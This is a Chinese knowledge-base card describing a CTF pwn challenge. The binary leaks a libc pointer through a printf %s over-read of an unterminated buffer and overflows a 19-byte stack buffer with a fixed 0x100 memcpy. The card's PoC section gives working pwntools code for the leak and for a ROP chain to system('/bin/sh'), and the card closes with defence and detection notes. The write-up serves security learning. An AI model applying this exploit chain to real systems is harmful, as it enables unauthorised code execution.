---
id: ctf-pwn-menu-nonul-printf-stack-overread-leak-memcpy-overflow-ret2libc
title: 菜单题双 case 分工：read 读满不补 NUL 的栈缓冲区经 printf %s 越界打印带出相邻 libc 指针，另一 case 的 memcpy 固定 0x100 覆盖 19 字节栈缓冲区 ret2libc
type: scenario
domain: ctf
path: ctf/pwn
technique: menu-nonul-printf-stack-overread-leak-memcpy-fixed-overflow-ret2libc
tags:
- ctf
- pwn
- stack
- leak
- printf
- overread
- memcpy
- overflow
- ret2libc
- rop
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1104
  verified_at: '2026-12-13T02:19:40+08:00'
  notes: 已对照原文全文与25张图核对：read(0,buf,0x50)不补NUL后printf %s越界带出栈上__rtld_global等指针，dest[19]@rbp-0x40、memcpy固定0x100、0x48填充到返回地址与ROP链均与截图/exp一致；libc偏移为原环境专用值；未复跑
url: /docs/ctf/pwn/ctf-pwn-menu-nonul-printf-stack-overread-leak-memcpy-overflow-ret2libc/
draft: false
kb_aliases:
- printf %s 读到栈上残留指针
- read 不补 NUL 越界打印
- C String 泄露 libc
- memcpy 0x100 栈溢出
- 双 case 泄露加溢出
- 固定长度 memcpy 覆盖小栈缓冲区
---

## 一句话结论

同一菜单程序里，case A 用 `read(0, buf, 0x50)` 恰好读满栈缓冲区且不补 NUL，随后 `printf("C String: %s\n", buf)` 会越过缓冲区继续打印后续栈槽，把相邻的 libc/ld 指针一并带出；case B 用 `memcpy(dest, c_str(v4), 0x100)` 把用户字符串按固定 0x100 长度拷进仅 19 字节的栈缓冲区，造成直接覆盖返回地址的栈溢出。先用 case A 泄露 libc 基址，再用 case B 的溢出布置 `pop rdi; /bin/sh; pop rsi; pop rdx,rbx; system` 的 ROP 链即可拿 shell。

## 原理

- **泄漏来自缺失的 NUL，而不是格式化字符串**：`read` 按长度读入不会自动写 NUL；缓冲区正好被填满时，`printf("%s")` 会继续读后续栈内存直到遇到 0 字节。栈上紧邻缓冲区的位置常残留库函数返回地址或保存的指针（调试可见 `__rtld_global`、`std::basic_ostream` 相关地址），输出中就会跟在填充字符之后。
- **可预测的读取方式**：攻击者发送 `0x50` 个已知字符（如 `'a'`），`recvuntil('a'*0x50)` 定位边界，再取后续 6 字节（不足 8 字节时 `ljust(8, '\0')` 补零）即得到一个指针；减去该环境下库内已知偏移（示例 0x4b7040，随 libc 版本/patch 变化）得到 libc 基址。
- **为什么菜单题要拆两个 case**：泄漏 case 只需要“打印不崩溃”，不改变控制流；拿基址后，另一个 case 的溢出才能精确写入 `system`、gadget 与 `/bin/sh` 地址。两个 bug 相互独立，组合起来才是一条完整链。
- **溢出点**：case B 先读入 C++ 字符串，再 `memcpy(dest, std::string::c_str(v4), 0x100)`；`dest` 位于 `rbp-0x40` 附近且仅 19 字节，固定 0x100 的拷贝直接覆盖保存的 rbp 与返回地址，无需长度可控。
- **ROP 布局**：`dest` 起点到返回地址为 0x48（`dest` 在 rbp-0x40，加 0x40 到 rbp、再加 8 到返回地址）；溢出用 0x48 填充后依次放 `pop rdi; ret` → `/bin/sh` → `pop rsi; ret` → 0 → `pop rdx; pop rbx; ret` → 0 → 0 → `system`。多插的 `pop rsi`/`pop rdx` 也用于满足栈对齐/占位。
- **偏移为何要对现场**：泄漏值对应的符号（如 `__rtld_global` 或 libc 内某指针）会随 patchelf/libc 替换而变化，删除/重写官方偏移前应先在本机 libc 上核对，否则基址算错导致 ROP 失败。

## 触发条件

- 菜单程序同时存在：一个把用户输入读入栈缓冲区后以 `%s` 打印的路径（读满且不补 NUL），以及一个把用户字符串按固定长度 `memcpy` 到小栈缓冲区的路径。
- 溢出函数无栈 canary，或 canary 可被其它路径泄露；返回地址可被覆盖。
- 提供了 libc（或远程/libc 版本已知），泄漏值到 libc 基址的偏移可确定。
- 菜单允许在崩溃前重复进入不同 case（先泄露、再溢出）。

## 利用步骤

1. 逆出菜单各 case 的功能与栈布局：确认泄漏 case 的 `read` 长度与缓冲区大小、打印格式；确认溢出 case 的 `dest` 大小、拷贝长度与到返回地址的距离。
2. 进泄漏 case：发送正好填满缓冲区的已知字符（如 0x50 个 `a`），接收回显的相同字符后继续接收至少 6 字节，得到相邻栈槽指针。
3. 用现场 libc 核对泄漏值来自哪个符号/偏移，计算 `libc_base = leak - offset`（示例环境为 `- 0x4b7040`，需按实际 libc 修正）。
4. 准备 ROP：`pop rdi; ret`、`pop rsi; ret`、`pop rdx; pop rbx; ret`、`system`、`/bin/sh` 字符串地址，均基于 libc 基址计算。
5. 进溢出 case：输入 0x48 字节填充 + ROP 链（必要时补对齐值），触发函数返回后执行 `system("/bin/sh")`。
6. 成功后通过交互 shell 读 flag/执行命令；若一次失败先核对栈对齐与返回地址距离。

## PoC

泄漏（示例环境）：

```python
p.sendlineafter(b'Please choose an option:', b'2')
p.sendlineafter(b'C++ String input:', b'inkey')
p.sendafter(b'C String input:', b'a' * 0x50)     # 正好填满，无 NUL
p.recvuntil(b'a' * 0x50)
libc_base = u64(p.recv(6).ljust(8, b'\x00')) - 0x4b7040
```

溢出 + ROP（gadget 偏移随 libc 调整）：

```python
rdi      = libc_base + 0x2A3E5        # pop rdi; ret
rsi      = libc_base + 0x16333A       # pop rsi; ret
rdx_rbx  = libc_base + 0x904A9        # pop rdx; pop rbx; ret
bin_sh   = libc_base + 0x1D8678
system   = libc_base + libc.sym['system']

p.sendlineafter(b'Please choose an option:', b'5')
payload = b'a' * 0x48 + flat([rdi, bin_sh, rsi, 0, rdx_rbx, 0, 0, system])
p.sendlineafter(b'Try to say something:', payload)
p.interactive()
```

说明：原文环境为本地启动、patchelf 替换 libc 后打通；`0x4b7040` 等偏移是该环境专用值，未复跑。

## 变体与关联

- 变体（泄露）：把 `%s` 换成 `puts`/`strlen`/`write` 输出同样会越界；缓冲区未清零时也可由前一次调用残留数据泄指针。
- 变体（溢出）：`strcpy`/`sprintf`/`memcpy` 固定长度、`std::string::data` 按错误长度拷贝都可造成同类覆盖；有 canary 时先经泄漏 case 或其它路径泄 canary。
- 关联：[[ctf-pwn-signed-length-unsigned-param-amplify-password-blank-ret2libc]]（同卡记录了 %s 越界打印未终止缓冲区泄 PIE 的用法）、[[ctf-pwn-offbynull-stack-migration-format-leak-ret2libc]]（格式化泄漏 + 栈迁移 ret2libc）、[[ctf-pwn-array-tail-offbyone-overwrite-loop-index-libc-leak-rop]]（数组越界改写配合 libc 泄露 ROP）。
- 边界：缓冲区后紧跟 0 字节或可读页边界会截断泄漏；编译器插入的 canary 会让直接覆盖返回地址失败；libc 偏移与现场不匹配是常见失败原因。

## 检测与防御

- 防御：`read` 后显式补 NUL（或用 `read` 返回值设置终止符）；打印前用 `%.*s` 限长；`memcpy` 使用 `min(len, sizeof(dest))` 或改用 `std::string`/`snprintf`；开启栈保护并保证 canary 不可泄露。
- 检测：同一进程先出现异常长度回显（超长填充后跟随指针字节）再立即进入另一功能，符合“先泄露后利用”的交互特征；ROP 链导致 `system`/`execve` 在非常规调用栈上执行。
